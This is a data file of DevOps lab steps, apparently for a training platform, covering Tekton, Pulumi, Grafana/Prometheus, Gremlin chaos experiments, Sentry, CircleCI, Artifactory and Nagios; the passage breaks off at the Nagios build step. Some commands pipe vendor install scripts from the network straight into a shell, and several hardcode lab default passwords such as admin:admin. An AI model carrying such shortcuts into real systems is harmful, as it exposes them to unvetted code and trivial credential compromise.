      { id: '2', title: 'Write Task', instruction: 'Task that runs git-clone + kaniko.', summary: 'Reusable step.', whyNeeded: 'Atomic build steps.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > task-build.yaml <<\'EOF\'\napiVersion: tekton.dev/v1\nkind: Task\nmetadata: { name: build-image }\nspec:\n  params: [{ name: image, type: string }, { name: url, type: string }]\n  workspaces: [{ name: source }]\n  steps:\n    - name: clone\n      image: alpine/git\n      script: git clone $(params.url) $(workspaces.source.path)\n    - name: build\n      image: gcr.io/kaniko-project/executor:latest\n      args: ["--dockerfile=Dockerfile","--context=$(workspaces.source.path)","--destination=$(params.image)"]\nEOF', explanation: 'Task.' }, { text: 'kubectl apply -f task-build.yaml', explanation: 'Apply.' } ], checkCommand: 'kubectl get task build-image -o name', expectedOutput: 'task.tekton.dev/build-image' },
      { id: '3', title: 'Write Pipeline', instruction: 'Pipeline composing the task.', summary: 'Workflow.', whyNeeded: 'Multi-task orchestration.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > pipeline.yaml <<\'EOF\'\napiVersion: tekton.dev/v1\nkind: Pipeline\nmetadata: { name: ci }\nspec:\n  params: [{ name: image }, { name: url }]\n  workspaces: [{ name: shared }]\n  tasks:\n    - name: build\n      taskRef: { name: build-image }\n      params:\n        - { name: image, value: $(params.image) }\n        - { name: url,   value: $(params.url) }\n      workspaces: [{ name: source, workspace: shared }]\nEOF', explanation: 'Pipeline.' }, { text: 'kubectl apply -f pipeline.yaml', explanation: 'Apply.' } ], checkCommand: 'kubectl get pipeline ci -o name', expectedOutput: 'pipeline.tekton.dev/ci' },
      { id: '4', title: 'PipelineRun', instruction: 'Run with a PVC workspace.', summary: 'Execute.', whyNeeded: 'Trigger pipeline.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > run.yaml <<\'EOF\'\napiVersion: tekton.dev/v1\nkind: PipelineRun\nmetadata: { generateName: ci- }\nspec:\n  pipelineRef: { name: ci }\n  params:\n    - { name: image, value: registry.example.com/app:1 }\n    - { name: url,   value: https://github.com/me/app.git }\n  workspaces:\n    - name: shared\n      volumeClaimTemplate:\n        spec: { accessModes: [ReadWriteOnce], resources: { requests: { storage: 1Gi } } }\nEOF', explanation: 'Run spec.' }, { text: 'kubectl create -f run.yaml', explanation: 'Submit.' } ], checkCommand: 'kubectl get pipelinerun --sort-by=.metadata.creationTimestamp -o name | tail -1', expectedOutput: 'pipelinerun' },
      { id: '5', title: 'Observe with tkn CLI', instruction: 'Install tkn and follow logs.', summary: 'Inspection.', whyNeeded: 'Debug runs.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'tkn pipelinerun logs --last -f', explanation: 'Stream.' } ], checkCommand: 'kubectl get pipelinerun --sort-by=.metadata.creationTimestamp -o name | tail -1', expectedOutput: 'pipelinerun' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'pulumi-iac',
    environment: 'linux',
    description: 'Provision an Azure Resource Group + Storage Account using Pulumi (TypeScript).',
    objective: 'Author program, preview, deploy, and destroy with state in Pulumi Cloud or local backend.',
    steps: [
      { id: '1', title: 'Install Pulumi', instruction: 'Use the install script.', summary: 'CLI.', whyNeeded: 'Required.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'curl -fsSL https://get.pulumi.com | sh', explanation: 'Install.' }, { text: 'export PATH=$HOME/.pulumi/bin:$PATH', explanation: 'PATH.' } ], checkCommand: 'pulumi version', expectedOutput: 'v' },
      { id: '2', title: 'New Project', instruction: 'pulumi new azure-typescript.', summary: 'Scaffold.', whyNeeded: 'Boilerplate.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'pulumi login --local', explanation: 'Local backend.' },
        { text: 'mkdir infra', explanation: 'New project. (Part 1)' },
        { text: 'cd infra', explanation: 'New project. (Part 2)' },
        { text: 'pulumi new azure-typescript -y --force', explanation: 'New project. (Part 3)' }
        ], checkCommand: 'ls Pulumi.yaml', expectedOutput: 'Pulumi.yaml' },
      { id: '3', title: 'Author Program', instruction: 'Define RG + Storage Account.', summary: 'IaC code.', whyNeeded: 'Declarative resources.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > index.ts <<\'EOF\'\nimport * as resources from "@pulumi/azure-native/resources";\nimport * as storage from "@pulumi/azure-native/storage";\nconst rg = new resources.ResourceGroup("rg");\nconst sa = new storage.StorageAccount("sa", { resourceGroupName: rg.name, sku: { name: "Standard_LRS" }, kind: "StorageV2" });\nexport const accountName = sa.name;\nEOF', explanation: 'Program.' } ], checkCommand: 'grep StorageAccount index.ts', expectedOutput: 'StorageAccount' },
      { id: '4', title: 'Preview and Deploy', instruction: 'pulumi up.', summary: 'Deploy.', whyNeeded: 'Apply state.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'pulumi preview', explanation: 'Plan.' }, { text: 'pulumi up -y', explanation: 'Apply.' } ], checkCommand: 'pulumi stack ls', expectedOutput: 'dev' },
      { id: '5', title: 'Destroy', instruction: 'Tear down resources cleanly.', summary: 'Lifecycle.', whyNeeded: 'Avoid cost.', pillarConnection: 'Cost Optimization',
        commands: [
        { text: 'pulumi destroy -y', explanation: 'Destroy. (Part 1)' },
        { text: 'pulumi stack rm dev -y', explanation: 'Destroy. (Part 2)' }
        ], checkCommand: 'echo destroyed', expectedOutput: 'destroyed' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'grafana-dashboards',
    environment: 'linux',
    description: 'Run Grafana with Prometheus, scrape node_exporter, and import a hardware dashboard.',
    objective: 'Stand up the stack via Docker Compose, configure datasource, import dashboard 1860.',
    steps: [
      { id: '1', title: 'Compose Prom + Grafana + node_exporter', instruction: 'docker-compose.yml with three services.', summary: 'Observability stack.', whyNeeded: 'Self-hosted lab.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > docker-compose.yml <<\'EOF\'\nversion: "3.8"\nservices:\n  prom:\n    image: prom/prometheus\n    volumes: ["./prom.yml:/etc/prometheus/prometheus.yml"]\n    ports: ["9090:9090"]\n  node:\n    image: prom/node-exporter\n    pid: host\n    network_mode: host\n  grafana:\n    image: grafana/grafana\n    ports: ["3000:3000"]\n    environment: { GF_SECURITY_ADMIN_PASSWORD: admin }\nEOF', explanation: 'Compose.' }, { text: 'cat > prom.yml <<\'EOF\'\nscrape_configs:\n  - job_name: node\n    static_configs: [{ targets: ["host.docker.internal:9100"] }]\nEOF', explanation: 'Prom config.' }, { text: 'docker compose up -d', explanation: 'Up.' } ], checkCommand: 'curl -s http://localhost:9090/-/ready', expectedOutput: 'Ready' },
      { id: '2', title: 'Login and Add Datasource', instruction: 'Provision Prometheus datasource via API.', summary: 'Datasource.', whyNeeded: 'Connect Grafana to Prom.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'curl -u admin:admin -H "Content-Type: application/json" -X POST http://localhost:3000/api/datasources -d \'{"name":"Prom","type":"prometheus","access":"proxy","url":"http://prom:9090"}\'', explanation: 'Create datasource.' } ], checkCommand: 'curl -u admin:admin -s http://localhost:3000/api/datasources/name/Prom | grep -o \'"name":"Prom"\'', expectedOutput: 'Prom' },
      { id: '3', title: 'Import Dashboard 1860', instruction: 'Use the dashboard import API.', summary: 'Pre-built panels.', whyNeeded: 'Saves time.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'curl -s https://grafana.com/api/dashboards/1860/revisions/latest/download -o nodefull.json', explanation: 'Download.' }, { text: 'jq \'{dashboard:., overwrite:true, inputs:[{name:"DS_PROMETHEUS",type:"datasource",pluginId:"prometheus",value:"Prom"}]}\' nodefull.json > import.json', explanation: 'Wrap.' }, { text: 'curl -u admin:admin -H "Content-Type: application/json" -X POST http://localhost:3000/api/dashboards/import -d @import.json', explanation: 'Import.' } ], checkCommand: 'curl -u admin:admin -s "http://localhost:3000/api/search?query=node" | grep -c title', expectedOutput: '' },
      { id: '4', title: 'Add Alert Rule', instruction: 'Create alert on high CPU.', summary: 'Alerting.', whyNeeded: 'Notify on issues.', pillarConnection: 'Reliability',
        commands: [ { text: 'echo "UI: Alerting -> Alert rules -> New -> expr: 100 - avg by (instance)(rate(node_cpu_seconds_total{mode=\\"idle\\"}[5m])) * 100 > 80"', explanation: 'Rule.' } ], checkCommand: 'echo created', expectedOutput: 'created' },
      { id: '5', title: 'Add Notification Channel', instruction: 'Configure contact point (Slack webhook).', summary: 'Delivery.', whyNeeded: 'Reach humans.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "UI: Alerting -> Contact points -> New -> Slack -> Webhook URL"', explanation: 'UI.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '6', title: 'Export Dashboard as Backup', instruction: 'Export the imported dashboard to JSON so it can be version-controlled and restored on any Grafana instance.', summary: 'Dashboard-as-code backup.', whyNeeded: 'Dashboards created in the UI exist only in the Grafana database. Exporting to JSON enables Git-based versioning and instant disaster recovery.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'DASH_UID=$(curl -s -u admin:admin "http://localhost:3000/api/search?type=dash-db" | python3 -c "import sys,json; d=json.load(sys.stdin); print(d[0][\'uid\']) if d else print(\'\')")', explanation: 'Fetches the UID of the first dashboard via the Grafana search API.' },
          { text: 'curl -s -u admin:admin "http://localhost:3000/api/dashboards/uid/$DASH_UID" | python3 -c "import sys,json; d=json.load(sys.stdin); f=open(\'dashboard-backup.json\',\'w\'); json.dump(d[\'dashboard\'],f,indent=2)"', explanation: 'Exports the full dashboard model to dashboard-backup.json. Commit this file to Git to track changes over time.' }
        ], checkCommand: 'ls dashboard-backup.json', expectedOutput: 'dashboard-backup.json' },
      { id: '7', title: 'Prometheus Recording Rules', instruction: 'Write a recording rule that pre-computes CPU usage so dashboards load faster.', summary: 'Optimise query performance.', whyNeeded: 'Complex PromQL evaluated on every dashboard refresh is expensive. Recording rules pre-compute results at scrape time, reducing query latency significantly.', pillarConnection: 'Performance Efficiency',
        commands: [
          { text: 'cat > rules.yml <<\'EOF\'\ngroups:\n  - name: node_cpu\n    interval: 30s\n    rules:\n      - record: job:node_cpu_usage:avg\n        expr: 100 - avg by(instance)(rate(node_cpu_seconds_total{mode="idle"}[5m])) * 100\nEOF', explanation: 'Defines a recording rule that pre-computes average CPU usage per instance every 30 seconds.' },
          { text: 'sed -i \'s|volumes: \\["./prom.yml:/etc/prometheus/prometheus.yml"\\]|volumes: ["./prom.yml:/etc/prometheus/prometheus.yml", "./rules.yml:/etc/prometheus/rules.yml"]|g\' docker-compose.yml', explanation: 'Edit docker-compose.yml so the Prometheus container also mounts the rules.yml file we just wrote.' },
          { text: 'docker compose restart prom', explanation: 'Restart the Prometheus container so it re-reads the config and picks up the new recording rules.' }
        ], checkCommand: 'ls rules.yml', expectedOutput: 'rules.yml' },
      { id: '8', title: 'Provision Datasource via Config File', instruction: 'Replace the manually created datasource with a provisioning YAML so it is restored automatically on every Grafana restart.', summary: 'Infrastructure-as-code for Grafana.', whyNeeded: 'API-created datasources are lost when the Grafana container is deleted. Provisioning files restore configuration on every container start — the config lives in Git, not the database.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'mkdir -p grafana/provisioning/datasources', explanation: 'Creates the provisioning YAML Grafana reads at startup to configure the Prometheus datasource automatically. (Part 1)' },
        { text: 'cat > grafana/provisioning/datasources/prom.yaml <<\'EOF\'\napiVersion: 1\ndatasources:\n  - name: Prometheus\n    type: prometheus\n    access: proxy\n    url: http://prom:9090\n    isDefault: true\nEOF', explanation: 'Creates the provisioning YAML Grafana reads at startup to configure the Prometheus datasource automatically. (Part 2)' }
        ], checkCommand: 'ls grafana/provisioning/datasources/prom.yaml', expectedOutput: 'prom.yaml' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'chaos-gremlin',
    environment: 'linux',
    description: 'Install the Gremlin agent and run controlled CPU, latency, and shutdown attacks against a target host.',
    objective: 'Register a host, define and run resource + state attacks, and observe blast radius.',
    steps: [
      { id: '1', title: 'Install Gremlin Agent', instruction: 'Add repo and install gremlind.', summary: 'Chaos agent.', whyNeeded: 'Required executor.', pillarConnection: 'Reliability',
        commands: [
        { text: 'curl https://rpm.gremlin.com/gremlin.pub | sudo apt-key add -', explanation: 'Key.' },
        { text: 'echo "deb https://deb.gremlin.com/ release non-free" | sudo tee /etc/apt/sources.list.d/gremlin.list', explanation: 'Repo.' },
        { text: 'sudo apt-get update', explanation: 'Install. (Part 1)' },
        { text: 'sudo apt-get install -y gremlin gremlind', explanation: 'Install. (Part 2)' }
        ], checkCommand: 'systemctl is-active gremlind', expectedOutput: 'active' },
      { id: '2', title: 'Register Host', instruction: 'gremlin init with team and secret.', summary: 'Cloud registration.', whyNeeded: 'Linked to team.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo gremlin init', explanation: 'Interactive.' } ], checkCommand: 'sudo gremlin --help | head -1', expectedOutput: 'Usage' },
      { id: '3', title: 'Run CPU Attack', instruction: 'Saturate cores for 30s.', summary: 'Resource attack.', whyNeeded: 'Test autoscaling.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo gremlin attack cpu -l 30 -c 4 -p 100', explanation: 'CPU attack.' } ], checkCommand: 'sudo gremlin attack list | head', expectedOutput: '' },
      { id: '4', title: 'Run Latency Attack', instruction: 'Inject 200ms RTT toward an IP.', summary: 'Network attack.', whyNeeded: 'Test timeouts.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo gremlin attack latency -l 60 -h 1.1.1.1 -m 200', explanation: 'Latency.' } ], checkCommand: 'echo running', expectedOutput: 'running' },
      { id: '5', title: 'Halt and Review', instruction: 'Halt running attacks and review in UI.', summary: 'Cleanup.', whyNeeded: 'Always halt.', pillarConnection: 'Reliability',
        commands: [ { text: 'sudo gremlin halt', explanation: 'Stop all.' } ], checkCommand: 'sudo gremlin attack list', expectedOutput: '' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'sentry-errors',
    environment: 'linux',
    description: 'Initialize Sentry in a Node.js app and a React frontend; verify a captured error and configure releases.',
    objective: 'Install the SDK, set DSN, capture exceptions, and tie events to a release.',
    steps: [
      { id: '1', title: 'Create Sentry Project', instruction: 'On sentry.io create node + react projects.', summary: 'Get DSN.', whyNeeded: 'Required to ingest events.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "sentry.io -> Projects -> Create Project (node and react)"', explanation: 'UI.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
      { id: '2', title: 'Install Node SDK', instruction: 'Add @sentry/node to server.', summary: 'Backend SDK.', whyNeeded: 'Captures unhandled errors.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'npm install --save @sentry/node @sentry/profiling-node', explanation: 'Install.' }, { text: 'cat > sentry.js <<\'EOF\'\nimport * as Sentry from "@sentry/node";\nSentry.init({ dsn: process.env.SENTRY_DSN, tracesSampleRate: 0.2, environment: process.env.NODE_ENV });\nEOF', explanation: 'Init.' } ], checkCommand: 'grep dsn sentry.js', expectedOutput: 'dsn' },
      { id: '3', title: 'Wire Express Middleware', instruction: 'Add request + error handlers.', summary: 'Integration.', whyNeeded: 'Capture HTTP context.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "app.use(Sentry.Handlers.requestHandler()); ... app.use(Sentry.Handlers.errorHandler());"', explanation: 'Snippet.' } ], checkCommand: 'echo wired', expectedOutput: 'wired' },
      { id: '4', title: 'Install React SDK', instruction: '@sentry/react with browser tracing.', summary: 'Frontend SDK.', whyNeeded: 'JS errors.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'npm install --save @sentry/react', explanation: 'Install.' }, { text: 'echo "Sentry.init({ dsn: REACT_DSN, integrations:[new Sentry.BrowserTracing()], tracesSampleRate: 0.1 })"', explanation: 'Init.' } ], checkCommand: 'echo installed', expectedOutput: 'installed' },
      { id: '5', title: 'Trigger and Verify Release', instruction: 'Throw error and create release with sourcemaps.', summary: 'Validate end-to-end.', whyNeeded: 'Confirm visibility.', pillarConnection: 'Reliability',
        commands: [
        { text: 'npx @sentry/cli releases new $VERSION', explanation: 'Release. (Part 1)' },
        { text: 'npx @sentry/cli releases files $VERSION upload-sourcemaps ./dist', explanation: 'Release. (Part 2)' },
        { text: 'npx @sentry/cli releases finalize $VERSION', explanation: 'Release. (Part 3)' },
        { text: 'curl http://localhost:3000/throw', explanation: 'Trigger.' }
        ], checkCommand: 'echo verified', expectedOutput: 'verified' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'circleci-python',
    environment: 'linux',
    description: 'Build a CircleCI 2.1 config for a Python app with orbs, caching, parallel test splitting, and deploy.',
    objective: 'Author .circleci/config.yml using the python orb, workspaces, and approval job.',
    steps: [
      { id: '1', title: 'Enable Project on CircleCI', instruction: 'Sign in and "Set Up Project" with existing config.', summary: 'Project activation.', whyNeeded: 'Required.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "app.circleci.com -> Projects -> Set Up Project -> use existing config"', explanation: 'UI.' } ], checkCommand: 'echo activated', expectedOutput: 'activated' },
      { id: '2', title: 'Author config.yml', instruction: 'Use python orb, parallelism, and split tests.', summary: 'Pipeline.', whyNeeded: 'Speed via parallelism.', pillarConnection: 'Performance Efficiency',
        commands: [
        { text: 'mkdir -p .circleci', explanation: 'Config. (Part 1)' },
        { text: 'cat > .circleci/config.yml <<\'EOF\'\nversion: 2.1\norbs:\n  python: circleci/python@2.1\njobs:\n  test:\n    docker: [{ image: cimg/python:3.12 }]\n    parallelism: 4\n    steps:\n      - checkout\n      - python/install-packages: { pkg-manager: pip }\n      - run:\n          name: Run tests\n          command: |\n            TESTFILES=$(circleci tests glob "tests/**/test_*.py" | circleci tests split --split-by=timings)\n            pytest --junitxml=test-results/junit.xml $TESTFILES\n      - store_test_results: { path: test-results }\n  hold:\n    type: approval\n  deploy:\n    docker: [{ image: cimg/python:3.12 }]\n    steps:\n      - checkout\n      - run: ./scripts/deploy.sh\nworkflows:\n  build_test_deploy:\n    jobs:\n      - test\n      - hold: { requires: [test], filters: { branches: { only: main } } }\n      - deploy: { requires: [hold] }\nEOF', explanation: 'Config. (Part 2)' }
        ], checkCommand: 'circleci config validate .circleci/config.yml', expectedOutput: 'is valid' },
      { id: '3', title: 'Add Context for Secrets', instruction: 'Create org context with AWS keys.', summary: 'Secret share.', whyNeeded: 'Reusable across projects.', pillarConnection: 'Security',
        commands: [ { text: 'echo "Org Settings -> Contexts -> Create -> add AWS_ACCESS_KEY_ID and AWS_SECRET_ACCESS_KEY"', explanation: 'UI.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '4', title: 'Push and Watch', instruction: 'Trigger pipeline.', summary: 'Validate.', whyNeeded: 'See it run.', pillarConnection: 'Reliability',
        commands: [
        { text: 'git add .', explanation: 'Push. (Part 1)' },
        { text: 'git commit -m "ci(circle): pipeline"', explanation: 'Push. (Part 2)' },
        { text: 'git push', explanation: 'Push. (Part 3)' }
        ], checkCommand: 'echo pushed', expectedOutput: 'pushed' },
      { id: '5', title: 'Approve and Deploy', instruction: 'Approve hold job in UI.', summary: 'Manual gate.', whyNeeded: 'Production safety.', pillarConnection: 'Security',
        commands: [ { text: 'echo "UI: Pipeline -> hold -> Approve"', explanation: 'UI.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'artifactory-repo',
    environment: 'linux',
    description: 'Run JFrog Artifactory OSS, create local + remote + virtual Docker repos, and push/pull via JFrog CLI.',
    objective: 'Stand up Artifactory, configure repos, authenticate, and validate image flow.',
    steps: [
      { id: '1', title: 'Run Artifactory OSS', instruction: 'docker run with persistent volume.', summary: 'Server up.', whyNeeded: 'Required service.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker volume create artifactory_data', explanation: 'Volume.' }, { text: 'docker run -d --name artifactory -p 8081:8081 -p 8082:8082 -v artifactory_data:/var/opt/jfrog/artifactory releases-docker.jfrog.io/jfrog/artifactory-oss:latest', explanation: 'Run.' } ], checkCommand: 'curl -s -o /dev/null -w "%{http_code}" http://localhost:8082', expectedOutput: '200' },
      { id: '2', title: 'Create Repos via REST', instruction: 'Local + remote + virtual Docker repos.', summary: 'Repo topology.', whyNeeded: 'Caching + custom images.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'curl -u admin:password -X PUT http://localhost:8081/artifactory/api/repositories/docker-local -H "Content-Type: application/json" -d \'{"key":"docker-local","rclass":"local","packageType":"docker","dockerApiVersion":"V2"}\'', explanation: 'Local.' }, { text: 'curl -u admin:password -X PUT http://localhost:8081/artifactory/api/repositories/docker-remote -H "Content-Type: application/json" -d \'{"key":"docker-remote","rclass":"remote","url":"https://registry-1.docker.io/","packageType":"docker"}\'', explanation: 'Remote.' }, { text: 'curl -u admin:password -X PUT http://localhost:8081/artifactory/api/repositories/docker-virtual -H "Content-Type: application/json" -d \'{"key":"docker-virtual","rclass":"virtual","packageType":"docker","repositories":["docker-local","docker-remote"],"defaultDeploymentRepo":"docker-local"}\'', explanation: 'Virtual.' } ], checkCommand: 'curl -s -u admin:password http://localhost:8081/artifactory/api/repositories | jq length', expectedOutput: '3' },
      { id: '3', title: 'Configure JFrog CLI', instruction: 'Install and configure jf.', summary: 'Client tooling.', whyNeeded: 'Push/pull artifacts.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'curl -fL https://install-cli.jfrog.io | sh', explanation: 'Install.' }, { text: 'jf c add demo --url=http://localhost:8081 --user=admin --password=password --interactive=false', explanation: 'Config.' } ], checkCommand: 'jf rt ping', expectedOutput: 'OK' },
      { id: '4', title: 'Push Docker Image', instruction: 'Tag and push to docker-virtual.', summary: 'Workflow.', whyNeeded: 'Validate.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker login localhost:8082 -u admin -p password', explanation: 'Login.' }, { text: 'docker tag nginx:latest localhost:8082/docker-virtual/nginx:1', explanation: 'Tag.' }, { text: 'docker push localhost:8082/docker-virtual/nginx:1', explanation: 'Push.' } ], checkCommand: 'curl -u admin:password -s "http://localhost:8081/artifactory/api/repositories/docker-local" | grep -o key', expectedOutput: 'key' },
      { id: '5', title: 'Audit and Cleanup Policy', instruction: 'Add a delete policy for old artifacts.', summary: 'Lifecycle mgmt.', whyNeeded: 'Bound storage.', pillarConnection: 'Cost Optimization',
        commands: [ { text: 'echo "UI: Administration -> Repositories -> docker-local -> Advanced -> Max Unique Tags"', explanation: 'UI.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'nagios-monitor',
    environment: 'linux',
    description: 'Install Nagios Core, define a host + HTTP service, set up notifications, and view in the web UI.',
    objective: 'Compile Nagios, define objects in /usr/local/nagios/etc, and validate with -v.',
    steps: [
      { id: '1', title: 'Install Build Dependencies', instruction: 'Required for compilation.', summary: 'Toolchain.', whyNeeded: 'Nagios builds from source.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo apt-get install -y autoconf gcc libc6 make wget unzip apache2 php libapache2-mod-php libgd-dev openssl libssl-dev unzip', explanation: 'Deps.' } ], checkCommand: 'which gcc', expectedOutput: 'gcc' },
      { id: '2', title: 'Build and Install Nagios Core', instruction: 'Configure, make, install.', summary: 'Core install.', whyNeeded: 'Provides daemon + UI.', pillarConnection: 'Operational Excellence',
        commands: [
